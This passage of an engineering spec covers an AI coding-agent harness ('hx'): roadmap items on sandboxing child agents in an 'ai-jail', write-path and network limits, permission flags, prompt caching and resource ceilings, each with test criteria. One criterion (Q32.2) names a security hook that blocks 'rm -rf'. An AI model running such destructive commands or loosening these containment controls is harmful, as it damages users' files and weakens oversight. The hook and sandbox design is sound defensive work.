- **Effort** P · **Risk** breaking profiles that depend on `yolo` · **P2** (rises to P1 if Q11.6 shows frequent BLOQUEADO)

| # | Criterion | How to verify |
|---|---|---|
| Q28.1 | `yolo` without `--unsafe-yolo` is refused; with the flag, the report has `warnings: ["yolo"]` | `test/cli.test.ts` "Q28.1" |
| Q28.2 | A tool without a declared `mutates` is treated as mutating for permission | `test/tools/registry.test.ts` "Q28.2" |

#### Q29 · Spill of large output (conditioned)
- **Origin:** H15. **Problem:** 200k-char ceiling (`loop.ts:59-64`), but the largest increment observed was ~8.7k tokens.
- **Proposal:** a result > 16k chars goes to `.ai/runs/<id>/spill/<n>.txt` with head, tail and path; reading the spill does not count toward exploration (or a contrary decision recorded). It only goes in if Q11 shows a gain.
- **Files:** `src/kernel/loop.ts`, `src/tools/fs.ts`.
- **Effort** P · **Risk** the model not reading what matters · **P2** · **Closed with data (Q62):** 17 of 275 single-tool turns exceed 16k characters (14 are `read_file`, which already cuts at 40k); the excess dragged along in the history is ~3.1% of the 45.4M input tokens, ~90% cached

| # | Criterion | How to verify |
|---|---|---|
| Q29.1 | A 100k output produces a spill and the model receives head+tail+path | `loop.test.ts` "Q29.1" |
| Q29.2 | `read_file` with an offset reads the spill without counting as exploration | `loop.test.ts` "Q29.2" |
| Q29.3 | Merge only with an A×B showing a drop in tokens without regression | Q11 report in the PR |

#### Q30 · Worktree for `spawn_team` children
- **Origin:** H19. **Problem:** ADR-0014 is only process; `team.ts` runs children in the same root.
- **Proposal:** `isolation: worktree` → `git worktree add` per child, returns `git diff` as a patch; the parent applies them in sequence and reports conflicts; removal guaranteed on abort; `node_modules` via symlink.
- **Files:** `src/tools/team.ts`, `src/operations/worktree.ts` (new).
- **Effort** M · **Risk** `bun-types` missing in the worktree (seen in `.claude/worktrees/simulados`) · **P2**

| # | Criterion | How to verify |
|---|---|---|
| Q30.1 | Each child receives its own worktree and returns a patch | `test/tools/team.test.ts` "Q30.1" in a temporary repo |
| Q30.2 | Two children on the same file: conflict reported without corrupting the main one | same file "Q30.2" |
| Q30.3 | `git worktree list` clean after success and abort | same file "Q30.3" |

#### Q31 · Default backend of `hx run` (operator's decision)
- **Origin:** H23; RC-P2-18. **Problem:** default `local` (`config.ts:367`); jail only for workers (`jail.ts:40`).
- **Proposal:** D7 — now: the report records the backend and emits `unsandboxed_run` on `local`. **If the operator chooses jail:** `hx init` writes `backend = "jail"` when `ai-jail` exists and falls back to `local` with a warning when it does not.
- **Decision (2026-10-03):** jail as the default, failing closed (D7). A missing `[operations].backend` means `jail`; without `ai-jail` on the PATH `buildOperations` throws an actionable error (install it or declare `backend = "local"`), it never falls back to `local` silently. Worktree git now works inside the jail (A12b).
- **Files:** `src/config/index.ts`, `src/cli-commands/init.ts`, `src/operations/factory.ts`, `src/operations/jail.ts`.
- **Effort** P · **Risk** gates that need network (`bun install`): see §12.2 · **P2** · **Implemented** (`3944a88`, `af6d887`, merge `e328ec1`; `68c7b5d` in the doctor)

| # | Criterion | How to verify |
|---|---|---|
| Q31.1 | The report records the backend; `local` emits `unsandboxed_run` | `test/orchestrator/unsandboxed-warning.test.ts` "Q31.1" |
| Q31.2 | `hx init` with `ai-jail` on the PATH generates `backend = "jail"`; without it, `local` with a warning | `test/cli-commands/init.test.ts` "Q31.2" |
| Q31.3 | A missing `[operations].backend` means `jail`, marked as undeclared | `test/config.test.ts` "Q31.3" |
| Q31.4 | Backend `jail` without `ai-jail` fails closed with an actionable message; a declared `local` never consults ai-jail | `test/operations/factory.test.ts` "Q31.4" |
| Q31.6–Q31.9 | Per-entry git mounting plan; real ai-jail: the orchestrator does status/add/commit/diff in a worktree, the worker only status/diff | `test/operations/jail-git.test.ts` "Q31.6"–"Q31.9" |
| Q31.10–Q31.11 | `.ai-jail` is not written (`--no-save-config`), is ignored in `hx init`'s `.gitignore` and does not count as an agent change | `test/cli-commands/init.test.ts` "Q31.10"; `test/operations/jail-git.test.ts` and `test/workflows/wiki-git.test.ts` "Q31.11" |

#### Q32 · Project hooks under `check` and the T1 dependency
- **Origin:** RC-P2-14; H30 (A5). **Problem:** `.ai/hooks/security_monitor.ts:5,14` watches `bash`, which does not exist (the tool is `run_command`), and uses `any` (`:7`); `biome check src test` (`package.json:10`) does not cover `.ai/`; `minimatch` (`package.json:35`) is a runtime dependency used only by `.ai/hooks/protected_paths.ts:2`.
- **Proposal:** rewrite `security_monitor` over `run_command` with a test (or remove it); include `.ai/hooks` in `check`; replace `minimatch` with `Bun.Glob` in `protected_paths.ts` and remove the dependency, or record the exception in CLAUDE.md T1.
- **Files:** `.ai/hooks/*.ts`, `package.json`, `biome.json`, `test/hooks/`.
- **Effort** P · **Risk** glob semantics → `protected_paths` tests · **P2**

| # | Criterion | How to verify |
|---|---|---|
| Q32.1 | `bun run check` covers `.ai/hooks` | inspection of `package.json` |
| Q32.2 | The hook blocks `run_command` with `rm -rf` (if kept) | `test/hooks/security-monitor.test.ts` "Q32.2" |
| Q32.3 | `package.json` without `minimatch`, or CLAUDE.md T1 cites the exception | `bun run check`; diff |

#### Q33 · Parallel reads (conditioned)
- **Origin:** RC-P2-17. **Problem:** `runToolCalls` is a sequential `for` (`loop.ts:435`); it only weighs on latency.
- **Proposal:** `Promise.all` for consecutive calls with a declared `read` effect, keeping the order of the `role:"tool"` messages. Only with Q11's measurement (wall_s).
- **Files:** `src/kernel/loop.ts`.
- **Effort** P · **Risk** stateful hooks · **P2** · **Closed with data (Q62):** 388 sequences of ≥ 2 reads in the same turn; parallelizing would save 138 s out of 20,645 s (0.67% of `wall_s`)

| # | Criterion | How to verify |
|---|---|---|
| Q33.1 | 3 reads of 100 ms finish in < 200 ms | `loop.test.ts` "Q33.1" |
| Q33.2 | Order of the results = order of the `tool_calls` | same test |

### Wave 5 — P3 backlog

| Item | Origin | Problem (evidence) | Criterion | How to verify | Files | Eff. |
|---|---|---|---|---|---|---|
| **Q34** Structured subagent output | H24 | `delegate` returns free text (`subagent.ts`); 0 uses in the runs | Q34.1: a profile with `output_schema` ends with a validated `complete_task`; schema error → ≤ 1 nudge | `test/tools/subagent.test.ts` "Q34.1" | `src/tools/subagent.ts`, `src/tools/team.ts`, `src/subagents/profiles.ts` | M |
| **Q35** Compaction that preserves the essentials | H25 | `microcompact` elides any `role:"tool"` in the middle, including `skill_open` (`compaction.ts:94-110`); it never fired | Q35.1: `skill_open` never elided; Q35.2: the summary carries "Arquivos tocados"; Q35.3: pre-summary transcript in a redacted `history-<n>.jsonl` | `test/kernel/compaction.test.ts` "Q35.1–3" | `src/kernel/compaction.ts` | M · **Implemented** (`abe586a`; guard `955d108`; A81) |
| **Q36** PLAN phase by capability (conditioned) | H26 (A11) | `implement.ts:23-119` has no PLAN | Q36.1: `plan: true` runs PLAN with `writePaths=[.ai/runs/<id>/plan.md]`; writes outside denied; Q36.2: its own tier | `test/workflows/runner.test.ts` "Q36.1–2" | `src/workflows/implement.ts`, `src/orchestrator/machine.ts` | M · **Implemented** (`6e17240`; A82) |
| **Q37** Hierarchical AGENTS.md with a ceiling and warning | H27 | only `AGENTS.md` (until 2026-10-06 in .ai/) (`config.ts:364`, `machine.ts:308-313`) | Q37.1: AGENTS.md from the root to the cwd concatenated; > 32 KiB emits `instructions_truncated` | `test/orchestrator/project-context.test.ts` "Q37.1" | `src/config/index.ts`, `src/orchestrator/machine.ts` | P |
| **Q38** Network by domain allowlist in the jail | H28 | `network[]` throws an error (`workers/runner.ts:63-67`) | Q38.1: `network: ["registry.npmjs.org"]` allows only that host; Q38.2: a denial emits `network_denied` | `test/operations/jail.test.ts` "Q38.1–2" (integration) | `src/operations/jail.ts`, `src/workers/runner.ts` | G |
| **Q39** Keep Rate of commits | H29 | no code permanence metric | Q39.1: `hx stats --keep-rate --since 30d` computes via `git blame` the lines from the `commit` tool still at HEAD | `test/cli-commands/stats.test.ts` "Q39.1" | `src/cli-commands/stats.ts` | M |

### Wave 6 — coexistence of wiki × ai-memory × compaction × cache × ai-jail

Items coming from the wiki session (ADR-0019/0020), validated in the code on 2026-10-03 against
`main` @ `885d11a`. The boundary between the layers is in ADR-0021. Q40, Q42, Q43 and Q47 were
merged into `main` in `a56a373`; Q43.5 in `7fb49bf`; Q44 in `c0e6335`/`79cd937` and, with the
per-path jail (A18), in `1ee4127`. Q45 lives in Q24's criteria. Q41 and Q46 remain conditioned
(G3, G5).

#### Q40 · Fail closed in `changedFiles` (git unavailable)
- **Origin:** wiki session. **Problem:** `changedFiles` returned `[]` when `git status --porcelain -uall` failed (`main` @ `885d11a`, `src/workflows/wiki.ts:19`): in the `spec` workflow the `escopo-docs` gate passed without seeing anything (`spec.ts:102`), and in `implement` the wiki impact was empty as if nothing had changed. Real case (A12): a worktree under ai-jail without the main repository mounted.
- **Proposal:** `changedFiles` returns `null` and emits `wiki_git_unavailable` once per run; `scopeGate` fails `escopo-docs` without git; `withWikiGate` records the impact as "unknown" (`state.data.wikiImpactUnknown`) and the reviewer receives that note. `implement.ts` does not change: the note arrives through `wikiReviewNote`.
- **Files:** `src/workflows/wiki.ts`, `src/workflows/spec.ts`; test `test/workflows/wiki-git.test.ts`.
- **Effort** P · **Risk** low (the `spec` workflow now fails where it used to lie) · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q40.1 | Git failing: `changedFiles` returns `null` and `wiki_git_unavailable` appears 1× per run | `test/workflows/wiki-git.test.ts` "Q40.1" |
| Q40.2 | `spec` workflow: without git at the start or at the end, `escopo-docs` fails with the message "git indisponível" | same file "Q40.2" |
| Q40.3 | `implement` workflow: without git, "unknown" impact in `wikiReviewNote` | same file "Q40.3" |
| Q40.4 | Real ai-jail: the worktree responds to git in both modes (orchestrator and worker), with the common `.git` mounted per entry (A12b); a common repo keeps responding. *Changed meaning in `af6d887`: before it proved the fail-closed, which Q40.1–Q40.3 keep covering when git is actually missing* | same file "Q40.4" (skipped if there is no `ai-jail`) |

#### Q41 · Stable → volatile order of the context (conditioned on Q12)
- **Origin:** wiki session; depends on Q12. **Problem:** `contextBlock()` pushes the `<wiki>` block (which varies with the task and with the catalog) before `<skills_disponiveis>` and `<portoes_de_validacao>` (`src/orchestrator/machine.ts:377,386-390`); everything becomes the prefix of messages[1] (`src/kernel/loop.ts:178`). A new wiki page invalidates the cache of the stable part that comes after it. The proxy passes on `cached_tokens` (A13), so the effect is measurable.
- **Proposal:** split `buildBriefing` (`src/wiki/briefing.ts:86`) into catalog (stable per run) and preload (volatile); order instructions → skills → gates → catalog → preload/design → task. It only goes in if the measurement shows a gain.
- **Files:** `src/orchestrator/machine.ts`, `src/wiki/briefing.ts`; `test/wiki/briefing.test.ts`.
- **Effort** P · **Risk** reordering changes what the model reads first · **P2** · **Conditioned:** Q12.1 merged and `cacheHitRate` from ≥ 3 real runs with an active wiki · **Revisited (Q62):** remains conditioned, without data (0 of the 28 runs with an active wiki). Small gain ceiling: without a wiki the cache already hits 0.89–0.94 in the 7 runs with `cachedTokens`; if the measurement with a wiki does not show Q41.2's +5 pp, it closes · **Implemented (2026-10-07, A83):** `018a960` — `buildBriefing` returns `catalog` (`<wiki>`) and `preload` (`<wiki_preload>`); the 1st message becomes instructions → CONTEXT.md → `<available_skills>` → `<run_context>` (with `<validation_gates>`) → `<wiki>` → `<wiki_preload>` → design → `<task>`. Q41.1 covered by `test/wiki/briefing.test.ts` and `test/orchestrator/wiki-integration.test.ts`; Q41.2 (k=3 measurement) pending · **Measured (2026-10-07, Q41.2): not met.** k=3 per arm, wiki changed between runs (`claude-sonnet-5-5`, `--no-review`, `hx init` project): average `cacheHitRate` before (`010e704`) 66.67% → after (`6eaab39`) 66.87% (+0.20 p.p.); runs 2–3: 71.62% → 71.84% (+0.22 p.p.); no run worse. Cause: hx does not emit `cache_control` and the 1st message is a single string, so the cache between runs stops at the end of the system prompt (1st call: 6440/6700 tokens cached, constant with the wiki changing); the new order would only pay off with an explicit breakpoint after `</validation_gates>`. Per A83, the order stays and the item closes without a proven gain. Runs `20261007T182739-981afd`, `182835-d7716b`, `182846-c6b0b1` (before); `182902-f7703e`, `182917-040c08`, `182930-8453b9` (after) · **Explicit breakpoint (2026-10-07, Q41.3):** real probe on CLIProxy with `claude-sonnet-5-5` (two calls, same large block, different ending): 1st message as a string → 2nd call with `cached_tokens` 0 (the proxy rewrites 21775 tokens); as parts without a mark → the proxy puts the breakpoint only at the end of the 1st part (21758 cached even with two large stable parts, 43408 tokens); with `cache_control: {type: "ephemeral"}` on the 2nd part → 43386 cached. `gpt-oss-120b-medium` accepts the field without error and ignores it; `gpt-5.5` out of quota that day (429). Implementation: `src/kernel/prompt-cache.ts` finds the end of the stable part (before the `<handoff>` of the 1st `<run_context>`, which changes per phase, otherwise after `</run_context>`; marks at the start of a line, the same as in `src/prompts/run-context.ts`) and the `LLMClient` splits, only on the wire, the 1st user message into `[estável + cache_control, resto]`, per model tried and only for Claude models; internal messages, compaction (Q42), event payloads and token counting keep the string, and the request to other models goes out byte for byte the same. Measured before choosing the boundary: between runs of the same project the 1st message only diverges inside the wiki catalog. `test/kernel/prompt-cache.test.ts` "Q41.3". **Q41.2 measured again: met.** Same recipe (k=3, wiki changed between runs): before (`main` `8a24741`) `cacheHitRate` 56.84% / 72.09% / 72.01% (average 66.98%), `main`'s 1st call with 0 / 6829 / 6829 tokens cached; after (`6e2c9d1`) 91.04% / 87.02% / 86.89% (average 88.32%, +21.34 p.p.; runs 2–3: 72.05% → 86.95%, +14.90 p.p.), 1st call with 6829 / 10166 / 10166 of ~10.6k; equivalent cost of the 3 runs US$ 0.136 → 0.085. Run 1 of the "before" arm started with the system cache cold (0); runs 2–3 are the clean comparison. Runs `20261007T213735-426938`, `213747-fcfd7f`, `213758-ab6a48` (before); `213825-171bd0`, `213836-cb5ffc`, `213855-4b08a3` (after)

| # | Criterion | How to verify |
|---|---|---|
| Q41.1 | With the wiki changed between two runs, the prefix up to `</portoes_de_validacao>` is byte-for-byte identical | `test/wiki/briefing.test.ts` "Q41.1" |
| Q41.2 | Average `cacheHitRate` (k=3) does not get worse and rises ≥ 5 p.p. with the new order | `hx stats` (Q14) before/after |
| Q41.3 | For Claude models, the 1st user message goes in parts with `cache_control` at the end of the stable part; for the others, the request does not change; compaction and payload intact | `test/kernel/prompt-cache.test.ts` "Q41.3" |

#### Q42 · Compaction × wiki invariant
- **Origin:** wiki session. **Problem:** the `<wiki>` briefing lives in messages[1] (`loop.ts:178`); `compact()` preserves the head (`src/kernel/compaction.ts:138`) and `microcompact()` skips `i < 2` (`compaction.ts:103`) — the invariant holds today, but it had no test and Q35 is going to touch that file.
- **Proposal:** guard test only (no change in `src/kernel/`).
- **Files:** `test/kernel/compaction-wiki.test.ts` (new).
- **Effort** P · **Risk** none · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q42.1 | `compact()` returns messages[1] with an identical `<wiki>` | `test/kernel/compaction-wiki.test.ts` "Q42.1" |
| Q42.2 | `microcompact()` elides tool results but not messages[1] | same file "Q42.2" |
| Q42.3 | Compaction followed by microcompaction still preserves `<wiki>` | same file "Q42.3" |

#### Q43 · ai-memory under the jail fails silently
- **Origin:** wiki session. **Problem:** A14 — `.catch(() => undefined)` in `src/memory/exporter.ts:42` (`main` @ `885d11a`); under `ai-jail -- hx mcp` (whole jail; the workers' `--no-network` does not affect the exporter, A17) without loopback, without the token or with the wrong default URL, no observation arrives and nothing warns. Unstable project scope (A15).
- **Proposal:** `MemoryExporter.onFailure(sink)`; on a run's 1st failure it emits `memory_export_failed` (`project`, `firstKind`, `error`) in the run's `EventLog` (`src/orchestrator/machine.ts`, 2 lines of wiring); `hx doctor` (text and `--json`, key `memoria`) shows URL, project, reachability and presence of `$tokenEnv`, and reminds that under the jail loopback must be allowed and the variable passed on. Exporting still does not bring down the run.
- **Files:** `src/memory/exporter.ts`, `src/orchestrator/machine.ts`, `src/cli.ts`; tests `test/memory/exporter.test.ts`, `test/cli.test.ts`.
- **Effort** P · **Risk** low · **P1** · **Implemented** (Q43.1–Q43.5; Q43.5 and the client following ai-memory's real contract in `7fb49bf`, exporter through `/hook` in `43ac01d`)

| # | Criterion | How to verify |
|---|---|---|
| Q43.1 | An `observe` failure emits `memory_export_failed` only once per run, with the error | `test/memory/exporter.test.ts` "Q43.1" |
| Q43.2 | The failure event is not re-exported (no loop) | same file "Q43.2" |
| Q43.3 | `hx doctor` shows an unreachable ai-memory and a missing token (text and JSON) | `test/cli.test.ts` "Q43.3" |
| Q43.4 | The orchestrator wires the sink to the run's `EventLog` | inspection of `Orchestrator.create` in `src/orchestrator/machine.ts` |
| Q43.5 | With `[memory].enabled = true` and without `[memory].project`, the doctor warns that the project comes from the folder name (unstable in a worktree, A15) | `test/cli.test.ts` and `test/config.test.ts` "Q43.5" |

#### Q44 · `wiki-curator` worker under the jail
- **Origin:** wiki session. **Problem:** the `spec` workflow's curator runs with the `curator` profile's permissions, and the scope is only checked afterwards, by the `escopo-docs` gate (`src/workflows/spec.ts`, `scopeGate`). A worker with `write_paths = ["docs/**"]` (ADR-0016) would prevent writing outside instead of failing it. But A12 shows that, in `--lockdown`, a worktree's git does not respond — with Q40 that always fails the scope.
- **Proposal:** worker profile `wiki-curator` in `.hx/workers.toml` with `write_paths = ["docs/**"]`; the `escopo-docs` gate stays as defense in depth, running outside the jail.
- **Delivered:** the `spec` workflow's DRAFT and CORRECT run as `ctx.worker("wiki-curator")` (vanilla `curator` profile, no network, no `run_command`, skill `wiki`); without the worker in the policy, they fall back to the `curator` agent with `wiki_curator_fallback`. Since `hx` does not exist inside the jail, the harness reserves the number and delivers the template skeleton; index, log and lint stay with the harness. The host-side tool `wiki_ingest` writes only in `docs/raw/`. A12's blocker fell with Q31 (A12b) and the lockdown write blocker with the per-path jail (A18). An unavailable jail fails before the model (`WorkerSetupError`, class `env`/`config`); `jail = false` is only accepted for a worker without `run_command`.
- **Files:** `.hx/workers.toml`, `src/workflows/spec.ts`, `src/workers/runner.ts`, `src/workers/scoped-fs.ts`, `src/operations/jail.ts`, `src/operations/secrets.ts`.
- **Effort** M · **Risk** git in lockdown (A12, resolved by A12b/A18) · **P2** · **Implemented** (`c0e6335`, `79cd937`, `1ee4127`)

| # | Criterion | How to verify |
|---|---|---|
| Q44.1 | The curator's writes outside `docs/` are denied at the source (not just failed at the gate) | `test/workflows/spec-worker.test.ts` and `test/workers/wiki-curator.test.ts` "Q44.1" |
| Q44.2 | `escopo-docs` stays green in a real worktree | real run of the `spec` workflow in a worktree — **not exercised**; goes into the real validation (§8.1) |
| Q44.7, Q44.13 | Real ai-jail, end to end: writes in `docs/`, is denied in `src/`, the root, `.env` and a symlink to the outside; a write that does not persist becomes an error, not "ok" | `test/workers/wiki-curator.test.ts` "Q44.7", "Q44.13" (skipped without `ai-jail`) |
| Q44.8–Q44.11 | DRAFT and CORRECT run as a worker; a policy widened by mistake still fails at `escopo-docs`; without a worker, it falls back to `curator` and warns | `test/workflows/spec-worker.test.ts` "Q44.8"–"Q44.11" |
| Q44.12, Q44.15 | Without ai-jail the worker fails before the model, with `failureClass` `env`/`config`; `jail = false` refused with `run_command` | `test/workflows/spec-worker.test.ts` "Q44.12"; `test/workers/scoped.test.ts` and `test/workflows/worker-failure.test.ts` "Q44.15" |
| Q44.14, Q44.18 | Reading, listing and searching run in the hx process (zero calls to the jail), respecting scope, secrets and symlinks; writing and shell go to the jail | `test/workers/scoped.test.ts` "Q44.14", "Q44.18" |
| Q44.17 | `wiki_ingest` only for profiles that declare it, only from `read_paths` to `write_paths` | `test/workers/scoped.test.ts` "Q44.17" |

#### Q45 · Handoff boundary (addition to Q24)
- **Origin:** wiki session. **Problem:** Q24 resumes from the local `state.json`; the ai-memory handoff is something else (an agent tool, A16). Without a boundary, `hx resume` could depend on an optional server.
- **Proposal:** new criteria in Q24 (below). No new code beyond Q24.
- **Files:** those of Q24. **Effort** P · **Risk** none · **P2** · **Delivered with a caveat:** the resume code does not touch ai-memory (confirmed by the search audit), but the tests ended up in `test/workflows/memory-handoff.test.ts` and prove little (§12, LOW); R3 did not strengthen them

| # | Criterion | How to verify |
|---|---|---|
| Q24.4 | `hx resume` works with `[memory].enabled = false` (only `state.json`) | `test/workflows/memory-handoff.test.ts` "Q24.4" (weak: does not set `enabled = false`) |
| Q24.5 | Resume does not claim an ai-memory handoff; that stays with the agent (F27) | `test/workflows/memory-handoff.test.ts` "Q24.5" (weak: does not inject a `MemoryClient` into the resume) |

#### Q46 · ai-memory → wiki promotion (conditioned on usage data)
- **Origin:** wiki session; ADR-0021 item 4. **Problem:** knowledge discovered and only recorded in ai-memory does not reach the wiki, which is what the reviewer and the CI read.
- **Proposal:** `hx wiki ingest` accepts a page/observation exported from ai-memory as a raw source (with sha256), and the curator distills it into a wiki page. Never automatic.
- **Files:** `src/wiki/` (ingest), `src/cli.ts`.
- **Effort** M · **Risk** importing untrusted text → goes through ingest + review · **P3** · **Conditioned:** ≥ 5 real cases where the information existed only in ai-memory · **Closed with data (Q62):** 0 `memory_*` calls and no `memory-sessions.jsonl` in the 28 runs; reopens with the first real case · **Implemented (2026-10-07, A84; supersedes the Q62 note):** `9137c41` — `hx wiki ingest <arquivo> --from-ai-memory (--workspace W --project P | --url ai-memory://…)` writes `docs/raw/ai-memory-<página>.md` with sha256, `trust: untrusted` and fenced literal content, secrets redacted; an identical re-ingestion is idempotent; the lint stops accepting `wiki-lint-ignore` for `raw-alterado` and `frontmatter-incompleto`

| # | Criterion | How to verify |
|---|---|---|
| Q46.1 | `hx wiki ingest <arquivo exportado do ai-memory>` writes the immutable source with sha256 | `test/wiki/command.test.ts` "Q46.1" |

#### Q47 · Boundary between the memory layers (docs)
- **Origin:** wiki session. **Problem:** no document said where "remember this" lives nor the order of trust between wiki, ai-memory, Claude Code's auto-memory and the scratchpad; `AGENTS.md` (until 2026-10-06 in .ai/) (which goes into every run) had no rule.
- **Proposal:** ADR-0021 + a short section in `AGENTS.md` (until 2026-10-06 in .ai/).
- **Files:** `docs/adr/ADR-0021-fronteira-entre-as-camadas-de-memoria-do-agente.md`, `AGENTS.md` (until 2026-10-06 in .ai/).
- **Effort** P · **Risk** none · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q47.1 | ADR-0021 created by `hx wiki new adr` and listed in the index | `bun src/cli.ts wiki lint` without error; `docs/index.md` |
| Q47.2 | `AGENTS.md` (until 2026-10-06 in .ai/) has the memory rule and stays < 100 lines | `wc -l .ai/AGENTS.md` |

### Wave 7 — governance of machine resources

#### Q48 · Memory and CPU ceiling, admission and one heavy run at a time
- **Origin:** operator's request (2026-10-04): a run nearly exhausted the machine's RAM and CPU. The cause was not documented; the item does not depend on it (ceiling + admission + observability). Proposal from a peer session validated in A19–A24.
- **Problem:** nothing in hx limited memory or CPU. The `Budget` covers tokens, USD and time (`src/kernel/budget.ts:14-27`); ai-jail 1.21 only limits NPROC/NOFILE/CORE (A19); two simultaneous runs added up their consumption, without warning.
- **Proposal (delivered):** module `src/kernel/resources.ts`, without an LLM and without a new dependency. (1) **Admission:** `MemAvailable` (`/proc/meminfo`) below `[resources].min_available_mb`, or a 1-min load above `max_load`, refuses the run before the preflight and before any LLM: `resources_refused`, `halted_resources`, `failureClass` `env`, exit 75. Without `/proc/meminfo` (macOS) admission by memory does not apply. (2) **One heavy run per machine** (`run`, `resume`, `check`, `eval`): a lock at `$XDG_RUNTIME_DIR/hx-run.lock` (without it, in `tmpdir`); the 2nd exits with 75 and the message says who holds the lock. `HX_ALLOW_PARALLEL=1` or `[resources].allow_parallel = true` allow it; the run's children do not compete (A22). (3) **Ceiling by cgroup:** the hx process enters a `systemd --user` scope with `MemoryMax`, `MemorySwapMax=0`, `CPUQuota`, `TasksMax` and `OOMPolicy=continue` (A20, A21), and `oom_score_adj = 500` (superseded by the OOM amendment below: hx keeps its inherited value, tools spawn at 1000). Without a cgroup: `resources_unbounded` in the run and a warning on the stderr of `check`/`eval`, never silently. (4) **OOM:** a child killed by the cgroup's OOM (`memory.events` `oom_kill`) closes the run in `halted_resources` (`env`, resumable), with `resources_oom`. (5) **`[resources]`:** `max_memory_mb` (default: 40% of RAM), `cpu_quota_pct` (50 × CPUs, in systemd %), `max_tasks` (4096), `min_available_mb` (10% of RAM), `max_load` (0, off: A24), `allow_parallel` (false); 0 turns the limit off. The effective ceiling appears in `hx doctor` (text and `--json`, key `recursos`) and in `report.json` (`resources`). `doctor`, `wiki` and `version` do not go through the governance.
- **Files:** `src/kernel/resources.ts` (new), `src/config/index.ts`, `src/workflows/runner.ts`, `src/workflows/types.ts`, `src/orchestrator/machine.ts`, `src/cli.ts`, `test/preload.ts`; tests `test/kernel/resources.test.ts`, `test/kernel/fixtures/resources-scope.ts`, `test/workflows/resources.test.ts`, `test/cli/resources.test.ts`.
- **Effort** M · **Risk** a false positive in admission blocks runs (0 turns off each limit; `min_available_mb` is 10% of RAM); hx killed by the OOM does not write a report (the cgroup's OOM picks the largest process, usually the tool) · **P1** · **Implemented**
- **Amendment 2026-10-21 (OOM, run `84d5d2`):** an agentic run died with exit 137, `hx resume` answered "run sem state.json" and its registry entry stayed without an `end`. (R1) hx shares the scope with its tools and the cgroup OOM kills the highest `oom_badness` (RSS + adj × limit / 1000); with hx and tools at the same adj (500, inherited) a large hx heap made hx the victim. Unprivileged, a process may raise its adj up to 1000 but only lower it down to the inherited `oom_score_adj_min` (measured: 200 in a `systemd --user` session, `0` gives EACCES), so lowering hx is not available. hx now keeps its inherited value and every tool spawn (`runShell` in `src/operations/local.ts`, both jail spawns in `src/operations/jail.ts`) goes through `spawnAsOomVictim` (`src/kernel/resources.ts`): hx raises itself to 1000, calls the synchronous `Bun.spawn`, and restores its base in the same tick, so the child inherits 1000 at fork with no race and no argv wrapper. A child at 1000 has badness above the whole limit; hx only reaches it when hx itself is the overrun. (R2) `--agentic` writes `state.json` (`mode: "agentic"`, task, root, branch, base and head commit, commits, delegations, last boundary) at start and on every `commit_done`/`delegate`/`child_start`/`delegate_done`/`child_done` (`src/orchestrator/agentic-run.ts`). `hx resume <id>` on such a run (`isAgenticRunDir`, `loadAgenticResume` in `src/workflows/runner.ts`; `Orchestrator.resumeAgentic`) does not resume mid-loop: it **relaunches the same task on the same working tree** in a new run, with a handoff saying where the previous attempt died, the commits it made and the pending diff, the spend summed and the judge's diff base kept at the original start; root and HEAD are checked as in S4 (`--force`). (R3) The registry `start` line records the hx pid; when a run starts, `reapDeadRuns` (`src/observability/run-index.ts`, pure `deadOpenRuns` over the index with an injected `isAlive`) appends an `end` with `outcome: "halted_killed"`, `reason: "process died"` for every open entry whose pid is dead. Entries written before the pid was recorded stay open. Tests: `test/kernel/resources.test.ts` "spawnAsOomVictim" and "Q48.4" (child adj 1000, hx below), `test/orchestrator/agentic-resume.test.ts`, `test/observability/run-index.test.ts`.

| # | Criterion | How to verify |
|---|---|---|
| Q48.1 | Available memory below the minimum (or load above the maximum): run refused before any LLM, with an event and `failureClass` `env`; doctor, wiki and version keep working | `test/kernel/resources.test.ts` "Q48.1" (injectable /proc reader); `test/workflows/resources.test.ts` "Q48.1"; `test/cli/resources.test.ts` "Q48.1" (`HX_PROC_ROOT`: `check` and `run` exit 75, `report.json` with `halted_resources`, 0 `llm_call`) |
| Q48.2 | Two runs on the same machine: the 2nd is refused (exit 75); `HX_ALLOW_PARALLEL=1` allows it | `test/kernel/resources.test.ts` "Q48.2" and `test/cli/resources.test.ts` "Q48.2" (lock in a tmpdir) |
| Q48.3 | With systemd --user, the tools run in a scope with the four ceilings (A20); without a cgroup, event `resources_unbounded` | `test/kernel/resources.test.ts` "Q48.3" (`busctl` argv; integration skipped without a working systemd --user, Q05.3 pattern); `test/workflows/resources.test.ts` "Q48.1/Q48.3" |
| Q48.4 | A memory overrun inside the scope becomes `halted_resources`, not a generic error | `test/kernel/resources.test.ts` "Q48.4" (real 160 MB scope, child allocating 1 GB: 137 and `oom_kill`, with hx alive); `test/workflows/resources.test.ts` "Q48.4" |
| Q48.5 | `hx doctor` (text and `--json`) shows the effective ceiling and whether the cgroup is available; `report.json` carries it | `test/cli/resources.test.ts` "Q48.5" and "Q48.1/Q48.5"; `test/workflows/resources.test.ts` "Q48.5" |
| Q48.6 | SPEC-0013 gains Q48 (this entry, with file:line evidence) and arbitrations A19–A24 in §4.1; `hx wiki index` run | `bun src/cli.ts wiki lint` without error |
| Q48.7 | `bun run check` green locally; CI green on ubuntu-24.04 and macos-latest on the branch | `gh run list --branch feat/q48-recursos` |

### Wave 8 — lifecycle of the ai-memory memory

#### Q49 · The end of the run closes the memory
- **Origin:** [ADR-0022](../adr/ADR-0022-ciclo-de-vida-da-memoria-do-ai-memory-microcompactacao-compactacao-por-conclusao-e-divisao-por-projeto.md) (decision) and the operator's request of 2026-10-05, which **prevails over the ADR where they conflict**: "keep a small record of the sessions already closed and only delete history with my consent". Evidence from the originating session checked in A26.
- **Problem:** each closed session opens a handoff that nobody closes (`session-end` creates a summary page + open handoff, A26); hx's `session-end` was fire-and-forget and the CLI's `process.exit` cut it off (A25); `tool_call` went to ai-memory with no option to cut it at the source besides `exclude_kinds`; without `[memory].project` the run wrote under the folder name (A15); there was no durable record of closed runs nor a pruning path with consent.
- **Proposal (delivered):** (1) `run_end` closes the session: `session-end` goes out once and the CLI waits for the closing (A25). (2) A `completed*` run accepts its own session's handoff (`from_session_id`); `halted_*`/`failed_*` leave it open (A27). (3) `[memory].profile = "lean"` (A30). (4) Without an explicit project, memory stays off for the run and the doctor says so (A31). (5) Every closed run leaves a local record and a pinned page (A29). (6) No automatic path deletes; `hx memory prune` shows and only deletes with `--yes` (A28, A32). Each step is best effort: a failure becomes `memory_export_failed` (once per run, Q43) and does not change the outcome.
